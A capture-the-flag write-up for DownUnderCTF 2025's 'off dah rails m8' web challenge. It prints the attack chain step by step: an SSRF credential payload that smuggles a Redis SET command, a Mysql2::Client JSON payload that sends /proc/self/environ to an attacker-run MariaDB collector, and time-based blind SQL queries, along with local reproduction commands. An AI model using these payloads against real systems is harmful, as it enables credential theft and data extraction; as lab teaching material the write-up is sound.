# off dah rails m8: from a blocked request to the flag

*DownUnderCTF 2025 · web · 5 solves*

The flag is stored in a database, but the challenge starts without usable database credentials. I solved it in stages: first, I got the gateway to write a login token into its Redis service. Then I used a Rails bug to make the app connect to a database I controlled and copy out its environment. That gave me credentials for the challenge database. Since the app never returns query results, I used the time each query took to recover the flag.

## Making a rejected request change Redis

The gateway checks HTTP Basic authentication. Basic auth sends a username and password together as a base64-encoded string. The gateway uses the username as a Redis key and checks whether the password matches its stored value.

The authentication check looks like this:

```go
ar, err := ValidateAuthToken(req)
if err != nil || !ar {
    http.Error(w, "invalid authentication token", http.StatusUnauthorized)
}
```

The handler writes a 401 response when the check fails, but it does not return. It keeps processing the request. So the 401 looks like a failure to the client, even though the gateway still makes another request behind the scenes.

To build that next request, the gateway puts the Basic-auth username and password directly into a URL:

```go
ba = u + ":" + p + "@"
return fmt.Sprintf("http://%s%s%s", ba, req.Host, req.URL.RequestURI()), nil
```

The values are not escaped first. That lets us use special URL characters inside the credentials to change where the gateway connects. The gateway tries to rewrite every destination so it points to Rails, using this regular expression:

```go
regexp.MustCompile(`^(https?://)(.*)(/.*)$`)
```

The crafted Basic-auth value is:

```text
mr:fatmonke@127.0.0.1:6379/hacker-user#\n
```

Here `\n` represents a real newline in the decoded credential. The `@` makes the URL point to the local Redis service at `127.0.0.1:6379`. The `#` starts a URL fragment: text after it is not sent as part of the outbound request. The newline in that fragment also stops the gateway's regular expression from matching, because `.` does not match newlines. The challenge's Go URL parser accepts the newline there, so the rewrite does not send the request back to Rails.

I send this request with the HTTP method `SET`. Redis accepts simple commands separated by spaces, and the request line that reaches it is:

```text
SET /hacker-user HTTP/1.1
```

Redis reads that as `SET key value`: it stores `HTTP/1.1` under the key `/hacker-user`. That gives us a valid Basic-auth pair for the Rails app: username `/hacker-user`, password `HTTP/1.1`. The first request still gets a 401 response, so the status code does not show that the Redis write worked.

## Getting Rails to load our file

Rails checks credentials against the same Redis store, so the new login token gets us through the gateway. The controller then loads a JSON file whose path comes from the request and creates the Ruby class named in that file:

```ruby
config_hash = JSON.load_file(params[:config])
config_hash["type"].constantize.new(config_hash["arg"])
```

`constantize` turns a name such as `Mysql2::Client` into a Ruby class, and `.new` calls that class with the options we supply. The app does not restrict which class name we can choose. If we can get a JSON file where Rails can read it, we can make it create a MySQL client with our settings.

I used a multipart file upload to get that JSON into Rails. Rack, the part of the Rails stack that handles incoming web requests, saves uploaded files to temporary files before Rails checks whether the requested route exists. So even though `POST /upload` is not a real route, its upload is parsed first and leaves a temporary file open in the Puma server process.

On Linux, `/proc/self/fd/<n>` is a path to an open file descriptor. A file descriptor is just the process's number for an open file; `self` means the current Rails process. The temporary file can still be read through this path even if its original name has been removed. The solver tries these paths as the `config` value until Rails finds the uploaded JSON. This only works while Rack's temporary file is still open.

## Using MySQL to copy out the Rails environment

The `Mysql2::Client` constructor connects to a database and can run an `init_command` as soon as it connects. MySQL's `LOAD DATA LOCAL INFILE` command makes the client read a file from its own machine and send that file to the database server. Since the client runs inside Rails, `/proc/self/environ` refers to the Rails process's environment.

I point the client at a MariaDB collector I control and ask it to copy the environment into a table named `leaks`:

```json
{
  "type": "Mysql2::Client",
  "arg": {
    "host": "collector",
    "username": "exfil",
    "password": "exfil-pass",
    "database": "exfil",
    "local_infile": true,
    "init_command": "LOAD DATA LOCAL INFILE '/proc/self/environ' INTO TABLE leaks"
  }
}
```

The copied environment contains `DB_USER` and `DB_PASSWORD`, which let us connect to the challenge database. It does not contain the flag: the startup script puts the flag in the database and removes it from the environment before starting Rails.

We can now make Rails create another MySQL client, this time pointed at the challenge database on `127.0.0.1:3306`. The controller only tells us whether the client was created successfully; it does not show us the query result. To get the flag out, we make each query take a time based on the data it reads.

## Reading the flag from response times

The flag has ten hexadecimal characters between `DUCTF{` and `}`. The solver reads two characters per query and turns their value into a delay:

```sql
SELECT SLEEP(
  CAST(CONV(SUBSTRING(flag, 7, 2), 16, 10) AS UNSIGNED) * 0.04
) FROM flag;
```

SQL counts string positions from 1, so position 7 is the first character after `DUCTF{`. `CONV(..., 16, 10)` changes the two hexadecimal characters into a decimal number, and `SLEEP` waits for that number multiplied by 0.04 seconds. For example, `6f` is 111 in decimal, so the query waits about 4.44 seconds.

The solver first sends a `SLEEP(0)` control query to measure the ordinary request time. It subtracts that baseline from the five flag-query times, then turns each delay back into a pair of hexadecimal characters:

```python
value = int((elapsed - baseline) / delay + 0.15)
```

Here `delay` is `0.04` seconds. The extra `0.15` is a small adjustment tuned for the local run. Network or scheduling delays can still shift a recovered value, and the solver only checks that each result is in range; it does not verify the completed flag independently. The gateway also has a ten-second timeout, so this timing method cannot read every possible byte: `ff` would ask MySQL to wait 10.2 seconds before overhead.

There is one more practical detail: the solver needs the number of the open temporary file. Those numbers are not reliably spaced by a fixed amount, because the forwarded requests use a varying number of open connections. After finding one file, the solver searches upward from its descriptor number for the next one. It also uploads the control query and all five flag queries in one multipart request. Rack creates those temporary files together, which gives the solver a better chance of using them before cleanup closes them.

The first descriptor, `13`, came from the local environment; it is not guaranteed to be the same elsewhere. The solver lets you change it with `--first-fd`. Searching arbitrary low numbers is risky because one of them could be a pipe, and trying to read it could leave a Rails worker waiting for data.

[`solve.py`](solve.py) automates the full chain. It uses a raw socket for the first specially crafted request that writes to Redis, then switches to normal HTTP requests once it has a valid login.

## Reproducing the local run

The downloadable challenge archive contains a placeholder `FAKE{...}` value. The screenshot below shows a local run using the event values from the organizers' [public challenge source](https://github.com/DownUnderCTF/Challenges_2025_Public/tree/main/web/off_dah_rails_m8), supplied explicitly to a local container. It does not claim that the archive itself contains the event flag.

The local setup uses two containers on the same Docker network: the challenge and a MariaDB server to collect the Rails environment. You will also need a MySQL-compatible command-line client on the host. The commands below create the network and collector, create its table, and start the challenge:

```sh
unzip off-dah-rails-m8.zip -d /tmp/off-dah-rails
docker build -t ductf2025-off-dah-rails-local /tmp/off-dah-rails/off-dah-rails-m8
docker network create ductf-odr-net

docker run -d --rm --name ductf-odr-collector --network ductf-odr-net \
  --network-alias collector -p 33306:3306 \
  -e MARIADB_ROOT_PASSWORD=collector-root \
  -e MARIADB_DATABASE=exfil -e MARIADB_USER=exfil -e MARIADB_PASSWORD=exfil-pass \
  mariadb:10.11 --local-infile=1
mysql -h 127.0.0.1 -P 33306 -u exfil -pexfil-pass exfil \
  -e 'CREATE TABLE leaks (data LONGBLOB);'

docker run -d --rm --name ductf-odr-target --network ductf-odr-net -p 31349:1337 \
  -e ADMIN_TOKEN=2973c412991451d5c1b9741a22444007e73c3d1412f92a654d23ffadd63ccc45 \
  -e FLAG='DUCTF{6f1409b9f6}' \
  -e DB_USER=thefatcontroller \
  -e DB_PASSWORD=de13c3cc60e134ff099875230ebfb9e6480635d273a1fea9d6b31f5766b75f59 \
  ductf2025-off-dah-rails-local
```

Wait for the collector to finish starting before creating the `leaks` table, and wait for the challenge services to come up before running the solver. From another terminal, install its Python dependencies and start it:

```sh
python3 -m pip install requests PyMySQL
python3 solve.py --host 127.0.0.1 --port 31349 --first-fd 13
```

The collector is available to the challenge as `collector:3306` and to the solver host as `127.0.0.1:33306`. The flag and database credentials above match the organizers' [public compose configuration](https://github.com/DownUnderCTF/Challenges_2025_Public/blob/main/web/off_dah_rails_m8/docker-compose.yml). The included capture shows five recovered pairs and the resulting flag matching the configured value:

![Local solver output, including the recovered suffix.](images/local-solver-run.png)
